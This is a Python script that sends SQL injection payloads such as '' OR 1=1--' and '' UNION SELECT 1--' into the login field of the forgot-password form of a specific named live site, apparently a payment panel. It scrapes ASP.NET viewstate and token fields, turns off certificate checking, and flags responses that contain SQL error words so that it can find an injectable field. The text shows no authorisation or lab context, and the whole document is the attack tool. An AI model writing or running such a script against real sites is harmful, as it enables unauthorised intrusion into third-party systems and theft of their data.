import requests,re,json,sys
requests.packages.urllib3.disable_warnings()
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
FP="https://panel.setupay.co.in/ForgotPassword"

def fld(h,n):
    m=re.search("name=\""+re.escape(n)+"\"[^>]*?value=\"([^\"]*)\"",h); return m.group(1) if m else ""

def txt(h):
    h=re.sub(r"<script.*?</script>"," ",h,flags=re.S|re.I); h=re.sub(r"<[^>]+>"," ",h); return re.sub(r"\s+"," ",h).strip()

def fp(payload):
    s=requests.Session(); s.headers.update({"User-Agent":UA,"Accept":"text/html,*/*"})
    h=s.get(FP,verify=False,timeout=25).text
    d={"__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__VIEWSTATEENCRYPTED":fld(h,"__VIEWSTATEENCRYPTED"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"hdnToken":fld(h,"hdnToken"),"txtLogin":payload,"btnFind":"Continue"}
    r=s.post(FP,data=d,verify=False,timeout=25)
    t=r.text; body=txt(t); low=body.lower()
    marks=[]
    if "could not find" in low: marks.append("NOTFOUND")
    if "security question" in low: marks.append("SECQ")
    if "step 02" in low or "step 2 /" in low: marks.append("STEP2")
    for k in ["exception","sql","odbc","syntax","error"]:
        if k in low: marks.append(k)
    print("PAYLOAD="+json.dumps(payload)+" st="+str(r.status_code)+" len="+str(len(t))+" marks="+json.dumps(marks))
    print("  TAIL="+body[-350:])

if __name__=="__main__":
    pls=["admin'","' OR 1=1--","' OR '1'='1'--","admin'--","1' OR '1'='1","admin' OR '1'='1","' UNION SELECT 1--","' OR 1=1#","admin' AND '1'='1","admin' AND '1'='2"]
    for p in pls: fp(p)
